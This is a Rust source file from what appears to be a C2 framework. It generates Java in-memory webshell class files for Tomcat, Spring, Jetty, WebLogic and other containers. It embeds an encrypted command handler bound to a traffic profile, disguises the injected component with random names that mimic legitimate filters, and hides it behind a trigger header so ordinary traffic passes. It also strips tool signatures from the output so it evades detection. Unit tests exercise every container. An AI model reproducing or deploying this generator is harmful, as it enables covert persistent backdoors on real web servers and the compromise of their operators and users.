//! Java memory-shell (`.class`) generator bound to a C2 traffic profile.
//!
//! The generator patches a container-specific Injector template class (Tomcat /
//! Spring / Jetty / Undertow / GlassFish / Resin / WebLogic / WebSphere /
//! TongWeb / BES / InforSuite component templates) and embeds a profile-driven
//! handler (`zq7kx.WsMemshellHandler`) gzip-compressed as hex chunks. The
//! handler speaks the exact same request carrier, chain steps and response
//! envelope as the selected `C2Profile`, and bootstraps the WSNP runtime from
//! the driver's WSN1 frame on first request.

use std::io::Write as _;

use base64::Engine as _;
use flate2::write::GzEncoder;
use flate2::Compression;
use rand::Rng;
use ws_core::{Result, WsError};
use ws_traffic::{C2Profile, RequestCarrierKind, ResponseChannelKind};

use crate::generator::GenerateOutput;
use crate::patch::patch_java_class_utf8_resize;
use crate::wsnext_c2::{build_profile_inputs, check_supported_steps, find_sub, CHANNEL_TOKEN};

/// Built-in template path used by the desktop generator catalog.
pub const JAVA_MEMSHELL_TEMPLATE: &str = "wsnext/java/memshell/payload.tpl";

const HANDLER_CLASS: &[u8] =
    include_bytes!("../../../assets/runtime/java/classes/zq7kx/WsMemshellHandler.class");

/// (container id, display label, supported component types)
pub const CONTAINERS: &[(&str, &str, &[&str])] = &[
    (
        "tomcat",
        "Tomcat",
        &["filter", "servlet", "listener", "valve"],
    ),
    ("spring", "Spring", &["controller", "interceptor"]),
    ("jetty", "Jetty", &["filter", "servlet", "listener"]),
    ("undertow", "Undertow", &["filter", "servlet", "listener"]),
    ("glassfish", "GlassFish", &["filter", "valve"]),
    ("resin", "Resin", &["listener"]),
    ("weblogic", "WebLogic", &["servlet", "listener"]),
    ("websphere", "WebSphere", &["servlet", "listener"]),
    ("tongweb", "TongWeb", &["filter"]),
    ("bes", "BES", &["filter"]),
    ("inforsuite", "InforSuite", &["filter"]),
];

pub fn supported_components(container: &str) -> Option<&'static [&'static str]> {
    let c = container.trim().to_ascii_lowercase();
    CONTAINERS
        .iter()
        .find(|(id, _, _)| *id == c)
        .map(|(_, _, comps)| *comps)
}

fn template_class(container: &str, component: &str) -> Option<&'static [u8]> {
    match (container, component) {
        ("tomcat", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/tomcat_filter.class"
        )),
        ("tomcat", "servlet") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/tomcat_servlet.class"
        )),
        ("tomcat", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/tomcat_listener.class"
        )),
        ("tomcat", "valve") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/tomcat_valve.class"
        )),
        ("spring", "controller") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/spring_controller.class"
        )),
        ("spring", "interceptor") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/spring_interceptor.class"
        )),
        ("jetty", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/jetty_filter.class"
        )),
        ("jetty", "servlet") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/jetty_servlet.class"
        )),
        ("jetty", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/jetty_listener.class"
        )),
        ("undertow", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/undertow_filter.class"
        )),
        ("undertow", "servlet") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/undertow_servlet.class"
        )),
        ("undertow", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/undertow_listener.class"
        )),
        ("glassfish", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/glassfish_filter.class"
        )),
        ("glassfish", "valve") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/glassfish_valve.class"
        )),
        ("resin", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/resin_listener.class"
        )),
        ("weblogic", "servlet") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/weblogic_servlet.class"
        )),
        ("weblogic", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/weblogic_listener.class"
        )),
        ("websphere", "servlet") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/websphere_servlet.class"
        )),
        ("websphere", "listener") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/websphere_listener.class"
        )),
        ("tongweb", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/tongweb_filter.class"
        )),
        ("bes", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/bes_filter.class"
        )),
        ("inforsuite", "filter") => Some(include_bytes!(
            "../../../assets/runtime/java/memshell/integra/inforsuite_filter.class"
        )),
        _ => None,
    }
}

#[derive(Debug, Clone, Default)]
pub struct JavaMemshellOptions {
    pub container: String,
    pub component: String,
    pub url_pattern: String,
    pub filter_name: String,
    pub header_key: String,
    pub header_value: String,
    pub runtime_key: String,
    pub output_base64: bool,
}

fn hex_lower(data: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut out = String::with_capacity(data.len() * 2);
    for b in data {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0f) as usize] as char);
    }
    out
}

fn rand_hex(len: usize) -> String {
    let mut rng = rand::thread_rng();
    const HEX: &[u8; 16] = b"0123456789abcdef";
    (0..len)
        .map(|_| HEX[rng.gen_range(0..16)] as char)
        .collect()
}

fn random_filter_name(component: &str) -> String {
    let mut rng = rand::thread_rng();
    let packages = [
        "org.springframework.web.filter",
        "org.apache.catalina.filters",
        "org.eclipse.jetty.servlets",
        "com.alibaba.druid.filter.stat",
        "org.apache.shiro.web.servlet",
        "com.example.web.filter",
    ];
    let filters = [
        "ImageAuthFilter",
        "CharsetEncodingFilter",
        "StatViewFilter",
        "CsrfTokenFilter",
        "SessionCheckFilter",
        "CorsSecurityFilter",
        "RequestValidationFilter",
        "ContentCacheFilter",
        "XssProtectionFilter",
        "TokenVerifyFilter",
        "AccessLogFilter",
        "TraceContextFilter",
    ];
    let simple = match component {
        "listener" => format!(
            "{}Listener",
            ["Request", "Session", "App", "Context", "Audit", "Lifecycle"][rng.gen_range(0..6)]
        ),
        "interceptor" => format!(
            "{}Interceptor",
            ["Auth", "Trace", "Log", "Session", "Handler", "Access"][rng.gen_range(0..6)]
        ),
        "valve" => format!(
            "{}Valve",
            ["Access", "Request", "Trace", "Gateway", "Audit", "Context"][rng.gen_range(0..6)]
        ),
        "servlet" => format!(
            "{}Servlet",
            ["Report", "Export", "Resource", "File", "Status", "View"][rng.gen_range(0..6)]
        ),
        "controller" => format!(
            "{}Controller",
            ["Report", "Resource", "Status", "Export", "Query", "Task"][rng.gen_range(0..6)]
        ),
        _ => {
            let pkg = packages[rng.gen_range(0..packages.len())];
            let cls = filters[rng.gen_range(0..filters.len())];
            return format!("{pkg}.{cls}");
        }
    };
    format!("com.example.web.{}", simple)
}

fn default_url_pattern(profile: &C2Profile) -> String {
    profile
        .uris
        .iter()
        .map(|u| u.trim())
        .find(|u| !u.is_empty())
        .map(str::to_string)
        .unwrap_or_else(|| "/api/health".to_string())
}

fn default_trigger_header(profile: &C2Profile) -> (String, String) {
    // Prefer a non-standard header carried by the profile request so normal
    // traffic to the same URL passes through the original chain.
    let standard = [
        "content-type",
        "accept",
        "accept-language",
        "user-agent",
        "origin",
        "referer",
        "content-length",
        "host",
        "connection",
    ];
    let mut fallback: Option<(String, String)> = None;
    for (k, v) in &profile.request_headers {
        let kl = k.trim().to_ascii_lowercase();
        if k.trim().is_empty() || v.trim().is_empty() || v.contains(CHANNEL_TOKEN) {
            continue;
        }
        if standard.iter().any(|s| *s == kl) {
            continue;
        }
        if kl.starts_with("x-") && kl != "x-requested-with" {
            return (k.trim().to_string(), v.trim().to_string());
        }
        if fallback.is_none() {
            fallback = Some((k.trim().to_string(), v.trim().to_string()));
        }
    }
    if let Some(pair) = &fallback {
        return pair.clone();
    }
    if let Some((k, v)) = profile
        .request_headers
        .iter()
        .find(|(k, v)| k.eq_ignore_ascii_case("x-requested-with") && !v.trim().is_empty())
    {
        return (k.trim().to_string(), v.trim().to_string());
    }
    (String::new(), String::new())
}

fn enc_b64(data: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(data)
}

fn enc_b64_str(text: &str) -> String {
    enc_b64(text.as_bytes())
}

fn encode_pairs(pairs: &[(String, String)]) -> String {
    pairs
        .iter()
        .map(|(k, v)| format!("{},{}", enc_b64_str(k), enc_b64_str(v)))
        .collect::<Vec<_>>()
        .join(";")
}

fn build_line_spec(profile: &C2Profile, user_key: &str, user_bind_key: &str) -> Result<String> {
    let inp = build_profile_inputs(profile, user_key, user_bind_key)?;
    check_supported_steps(&inp.req_steps, "request chain")?;
    check_supported_steps(&inp.resp_steps, "response chain")?;

    let req_steps: Vec<String> = inp
        .req_steps
        .iter()
        .rev()
        .filter(|s| !matches!(s, ws_traffic::ChainStep::Raw))
        .map(|s| s.as_str().to_string())
        .collect();
    let resp_steps: Vec<String> = inp
        .resp_steps
        .iter()
        .filter(|s| !matches!(s, ws_traffic::ChainStep::Raw))
        .map(|s| s.as_str().to_string())
        .collect();

    let carrier = &inp.carrier;
    let template = if carrier.template.is_empty() {
        CHANNEL_TOKEN.to_string()
    } else {
        carrier.template.clone()
    };
    let (carrier_pre, carrier_suf) = match carrier.kind {
        RequestCarrierKind::RawBody => {
            let tb = template.as_bytes();
            match find_sub(tb, CHANNEL_TOKEN.as_bytes()) {
                Some(pos) => (tb[..pos].to_vec(), tb[pos + CHANNEL_TOKEN.len()..].to_vec()),
                None => (Vec::new(), Vec::new()),
            }
        }
        _ => match template.find(CHANNEL_TOKEN) {
            Some(pos) => (
                template.as_bytes()[..pos].to_vec(),
                template.as_bytes()[pos + CHANNEL_TOKEN.len()..].to_vec(),
            ),
            None => (Vec::new(), Vec::new()),
        },
    };
    let carrier_kind = match carrier.kind {
        RequestCarrierKind::RawBody => "raw",
        RequestCarrierKind::FormParam => "form",
        RequestCarrierKind::UrlParam => "url",
        RequestCarrierKind::QueryRaw => "query",
        RequestCarrierKind::Header => "header",
        RequestCarrierKind::Cookie => "cookie",
    };

    let spec = &inp.spec;
    let token = CHANNEL_TOKEN.as_bytes();
    let (resp_prefix, resp_suffix) = match &spec.response_channel {
        ResponseChannelKind::Body => {
            let pos = find_sub(&spec.response_body, token).ok_or_else(|| {
                WsError::Generator(
                    "C2 profile responseBody must contain @@@CHANNEL for the body response channel"
                        .to_string(),
                )
            })?;
            let mut prefix = spec.response_body_start.clone();
            prefix.extend_from_slice(&spec.response_body[..pos]);
            let mut suffix = spec.response_body[pos + token.len()..].to_vec();
            suffix.extend_from_slice(&spec.response_body_end);
            (prefix, suffix)
        }
        _ => (Vec::new(), Vec::new()),
    };
    let (resp_channel, resp_name) = match &spec.response_channel {
        ResponseChannelKind::Body => ("body", String::new()),
        ResponseChannelKind::Header(name) => ("header", name.clone()),
        ResponseChannelKind::Cookie(name) => ("cookie", name.clone()),
    };
    let channel_header = match &spec.response_channel {
        ResponseChannelKind::Header(name) => Some(name.as_str()),
        _ => None,
    };
    let channel_cookie = match &spec.response_channel {
        ResponseChannelKind::Cookie(name) => Some(name.as_str()),
        _ => None,
    };
    let headers: Vec<(String, String)> = spec
        .response_headers
        .iter()
        .filter(|(k, v)| {
            !channel_header.is_some_and(|name| name.eq_ignore_ascii_case(k))
                && !v.contains(CHANNEL_TOKEN)
        })
        .cloned()
        .collect();
    let cookies: Vec<(String, String)> = spec
        .response_cookies
        .iter()
        .filter(|(k, v)| {
            !channel_cookie.is_some_and(|name| name.eq_ignore_ascii_case(k))
                && !v.contains(CHANNEL_TOKEN)
        })
        .cloned()
        .collect();

    let mut lines: Vec<String> = Vec::new();
    lines.push(format!("carrierKind={carrier_kind}"));
    lines.push(format!("carrierName={}", enc_b64_str(&carrier.name)));
    lines.push(format!("carrierPre={}", enc_b64(&carrier_pre)));
    lines.push(format!("carrierSuf={}", enc_b64(&carrier_suf)));
    lines.push(format!(
        "reqStripStart={}",
        spec.request_channel_start.len()
    ));
    lines.push(format!("reqStripEnd={}", spec.request_channel_end.len()));
    lines.push(format!("requestSteps={}", req_steps.join(",")));
    lines.push(format!("keyXor={}", enc_b64(&inp.keys.xor_key)));
    lines.push(format!("keyRc4={}", enc_b64(&inp.keys.rc4_key)));
    lines.push(format!("keyAes128={}", enc_b64(&inp.keys.aes128_key)));
    lines.push(format!("keyAes256={}", enc_b64(&inp.keys.aes256_key)));
    lines.push(format!("keyAes256Iv={}", enc_b64(&inp.keys.aes256_iv)));
    lines.push(format!("bindKey={}", enc_b64_str(&inp.keys.bind_key)));
    lines.push(format!("responseChannel={resp_channel}"));
    lines.push(format!("responseName={}", enc_b64_str(&resp_name)));
    lines.push(format!("responsePrefix={}", enc_b64(&resp_prefix)));
    lines.push(format!("responseSuffix={}", enc_b64(&resp_suffix)));
    lines.push(format!(
        "responseWrapStart={}",
        enc_b64(&spec.response_channel_start)
    ));
    lines.push(format!(
        "responseWrapEnd={}",
        enc_b64(&spec.response_channel_end)
    ));
    lines.push(format!("responseSteps={}", resp_steps.join(",")));
    lines.push(format!("headers={}", encode_pairs(&headers)));
    lines.push(format!("cookies={}", encode_pairs(&cookies)));
    lines.push(format!("responseCode={}", spec.response_code));
    Ok(lines.join("\n"))
}

fn contains_ignore_ascii_case(haystack: &[u8], needle: &str) -> bool {
    let n = needle.as_bytes();
    if n.is_empty() || haystack.len() < n.len() {
        return false;
    }
    haystack
        .windows(n.len())
        .any(|w| w.iter().zip(n).all(|(a, b)| a.eq_ignore_ascii_case(b)))
}

/// Generate a Java memory-shell `.class` (or Base64 text) bound to `profile`.
pub fn render_java_memshell(
    profile: &C2Profile,
    user_key: &str,
    user_bind_key: &str,
    opts: &JavaMemshellOptions,
    filename: Option<&str>,
) -> Result<GenerateOutput> {
    let container = opts.container.trim().to_ascii_lowercase();
    let component = opts.component.trim().to_ascii_lowercase();
    let tpl = template_class(&container, &component).ok_or_else(|| {
        let supported = CONTAINERS
            .iter()
            .map(|(id, _, comps)| format!("{id}({})", comps.join("/")))
            .collect::<Vec<_>>()
            .join(", ");
        WsError::Generator(format!(
            "unsupported Java memshell template: {container}_{component} (supported: {supported})"
        ))
    })?;

    let spec_text = build_line_spec(profile, user_key, user_bind_key)?;

    let (handler, n) =
        patch_java_class_utf8_resize(HANDLER_CLASS, &[("__WSNEXT_MEMSPEC__", &spec_text)])?;
    if n == 0 {
        return Err(WsError::Generator(
            "memshell handler template is missing the SPEC placeholder".to_string(),
        ));
    }
    let mut gz = GzEncoder::new(Vec::new(), Compression::best());
    gz.write_all(&handler)?;
    let gz_bytes = gz.finish()?;
    let hex = hex_lower(&gz_bytes);

    let runtime_key = if opts.runtime_key.trim().is_empty() {
        format!("wx_{}", rand_hex(12))
    } else {
        opts.runtime_key.trim().to_string()
    };
    let url_pattern = if opts.url_pattern.trim().is_empty() {
        default_url_pattern(profile)
    } else {
        opts.url_pattern.trim().to_string()
    };
    let url_pattern = if url_pattern.starts_with('/') {
        url_pattern
    } else {
        format!("/{url_pattern}")
    };
    let filter_name = if opts.filter_name.trim().is_empty() {
        random_filter_name(&component)
    } else {
        opts.filter_name.trim().to_string()
    };
    let (mut header_key, mut header_value) = (
        opts.header_key.trim().to_string(),
        opts.header_value.trim().to_string(),
    );
    if header_key.is_empty() && header_value.is_empty() {
        let (k, v) = default_trigger_header(profile);
        header_key = k;
        header_value = v;
    } else if !header_key.is_empty() && header_value.is_empty() {
        if let Some((_, v)) = profile
            .request_headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(&header_key))
        {
            header_value = v.trim().to_string();
        }
    }

    let container_label = CONTAINERS
        .iter()
        .find(|(id, _, _)| *id == container)
        .map(|(_, label, _)| *label)
        .unwrap_or(container.as_str());
    let component_label = match component.as_str() {
        "filter" => "Filter",
        "servlet" => "Servlet",
        "listener" => "Listener",
        "valve" => "Valve",
        "controller" => "Controller",
        "interceptor" => "Interceptor",
        other => other,
    };
    let header_display = if header_key.trim().is_empty() {
        "（无需触发头）".to_string()
    } else if header_value.trim().is_empty() {
        header_key.clone()
    } else {
        format!("{header_key}: {header_value}")
    };
    let info = vec![
        ("中间件".to_string(), container_label.to_string()),
        ("组件类型".to_string(), component_label.to_string()),
        ("请求路径".to_string(), url_pattern.clone()),
        ("组件名称".to_string(), filter_name.clone()),
        ("触发请求头".to_string(), header_display),
        (
            "输出格式".to_string(),
            if opts.output_base64 {
                "BASE64 (.txt)".to_string()
            } else {
                "Class (.class)".to_string()
            },
        ),
        ("Runtime Key".to_string(), runtime_key.clone()),
        ("流量配置".to_string(), profile.name.clone()),
    ];

    // 32 chunks of hex(gzip(handler)) patched into __GLUTTON_GZIP_00__..31__
    let chunk_len = hex.len().div_ceil(32);
    let mut patches: Vec<(String, String)> = Vec::new();
    for i in 0..32usize {
        let start = (i * chunk_len).min(hex.len());
        let end = ((i + 1) * chunk_len).min(hex.len());
        patches.push((
            format!("__GLUTTON_GZIP_{i:02}__"),
            hex[start..end].to_string(),
        ));
    }
    patches.push(("glutton-runtime-key".to_string(), runtime_key));
    patches.push(("glutton-url-pattern".to_string(), url_pattern));
    patches.push(("glutton-filter-name".to_string(), filter_name));
    patches.push(("glutton-header--key".to_string(), header_key));
    patches.push(("glutton-header-value".to_string(), header_value));
    // Neutralize the remaining brand-like proxy names used by listener/valve/interceptor templates.
    patches.push(("GlutListener".to_string(), "AppRequestListener".to_string()));
    patches.push((
        "GlutInterceptor".to_string(),
        "WebHandlerInterceptor".to_string(),
    ));
    patches.push(("GlutValve".to_string(), "EngineRequestValve".to_string()));

    let refs: Vec<(&str, &str)> = patches
        .iter()
        .map(|(k, v)| (k.as_str(), v.as_str()))
        .collect();
    let (class_bytes, replaced) = patch_java_class_utf8_resize(tpl, &refs)?;
    if replaced == 0 {
        return Err(WsError::Generator(
            "memshell template contains no patchable placeholders".to_string(),
        ));
    }
    if contains_ignore_ascii_case(&class_bytes, "__GLUTTON_GZIP_")
        || contains_ignore_ascii_case(&class_bytes, "glutton")
    {
        return Err(WsError::Generator(
            "generated memshell still contains template signature markers".to_string(),
        ));
    }
    if contains_ignore_ascii_case(&class_bytes, "wsnext") {
        return Err(WsError::Generator(
            "generated memshell contains forbidden wsnext signature".to_string(),
        ));
    }

    let ext = if opts.output_base64 { "txt" } else { "class" };
    let out_name = filename
        .map(str::to_string)
        .filter(|s| !s.trim().is_empty())
        .unwrap_or_else(|| format!("{container}_{component}.{ext}"));
    let bytes = if opts.output_base64 {
        base64::engine::general_purpose::STANDARD
            .encode(&class_bytes)
            .into_bytes()
    } else {
        class_bytes
    };
    Ok(GenerateOutput {
        bytes,
        filename: out_name,
        warnings: Vec::new(),
        info,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const PROFILE_YAML: &str = r#"name: biz_test
supportPayload:
  - java
requestEncryptionChain: "xor->gzip->base64->json"
responseDecryptionChain: "xor->gzip->base64->json"
staticVars:
  xorKey: "a7c3e9f1b5d20468"
  bindKey: "payload"
basicConfig:
  uris:
    - /api/report/export
request:
  requestMethod: POST
  requestBody: '{"digest":"@@@CHANNEL"}'
  requestHeaders:
    Content-Type: "application/json"
    X-Requested-With: "XMLHttpRequest"
response:
  responseBody: '{"ok":true,"data":"@@@CHANNEL"}'
  responseCode: 200
"#;

    #[test]
    fn builds_profile_memshell_for_all_supported_components() {
        let profile = C2Profile::parse("biz_test", PROFILE_YAML).unwrap();
        for (container, _, comps) in CONTAINERS {
            for comp in *comps {
                let opts = JavaMemshellOptions {
                    container: (*container).to_string(),
                    component: (*comp).to_string(),
                    ..Default::default()
                };
                let out = render_java_memshell(&profile, "key", "pass", &opts, None)
                    .unwrap_or_else(|e| panic!("{container}_{comp}: {e}"));
                assert!(out.filename.ends_with(".class"));
                assert!(
                    out.bytes.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]),
                    "{container}_{comp}: bad class magic"
                );
                let lower: Vec<u8> = out.bytes.iter().map(|b| b.to_ascii_lowercase()).collect();
                assert!(!contains_ignore_ascii_case(&lower, "glutton"));
                assert!(!contains_ignore_ascii_case(&lower, "wsnext"));
                let info = |label: &str| {
                    out.info
                        .iter()
                        .find(|(k, _)| k == label)
                        .map(|(_, v)| v.as_str())
                        .unwrap_or_else(|| panic!("{container}_{comp}: missing info {label}"))
                };
                assert!(info("请求路径").starts_with('/'));
                assert!(!info("组件名称").is_empty());
                assert!(info("触发请求头").contains("X-Requested-With"));
                assert!(!info("Runtime Key").is_empty());
            }
        }
    }

    #[test]
    fn embeds_handler_and_patches_placeholders() {
        let profile = C2Profile::parse("biz_test", PROFILE_YAML).unwrap();
        let opts = JavaMemshellOptions {
            container: "tomcat".to_string(),
            component: "filter".to_string(),
            url_pattern: "/api/image/convert".to_string(),
            filter_name: "".to_string(),
            header_key: String::new(),
            header_value: String::new(),
            runtime_key: String::new(),
            output_base64: false,
        };
        let out = render_java_memshell(&profile, "key", "pass", &opts, None).unwrap();
        let as_str = String::from_utf8_lossy(&out.bytes);
        assert!(as_str.contains("/api/image/convert"));
        // template's static header trigger defaults to the profile's X-Requested-With header
        assert!(as_str.contains("X-Requested-With"));
        assert!(as_str.contains("XMLHttpRequest"));

        let b64_opts = JavaMemshellOptions {
            output_base64: true,
            ..opts
        };
        let b64_out =
            render_java_memshell(&profile, "key", "pass", &b64_opts, Some("out.txt")).unwrap();
        assert_eq!(b64_out.filename, "out.txt");
        let txt = String::from_utf8(b64_out.bytes.clone()).unwrap();
        let decoded = base64::engine::general_purpose::STANDARD
            .decode(txt)
            .unwrap();
        assert!(decoded.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]));
    }

    #[test]
    fn rejects_unsupported_combinations() {
        let profile = C2Profile::parse("biz_test", PROFILE_YAML).unwrap();
        let opts = JavaMemshellOptions {
            container: "tomcat".to_string(),
            component: "controller".to_string(),
            ..Default::default()
        };
        assert!(render_java_memshell(&profile, "key", "pass", &opts, None).is_err());
    }
}
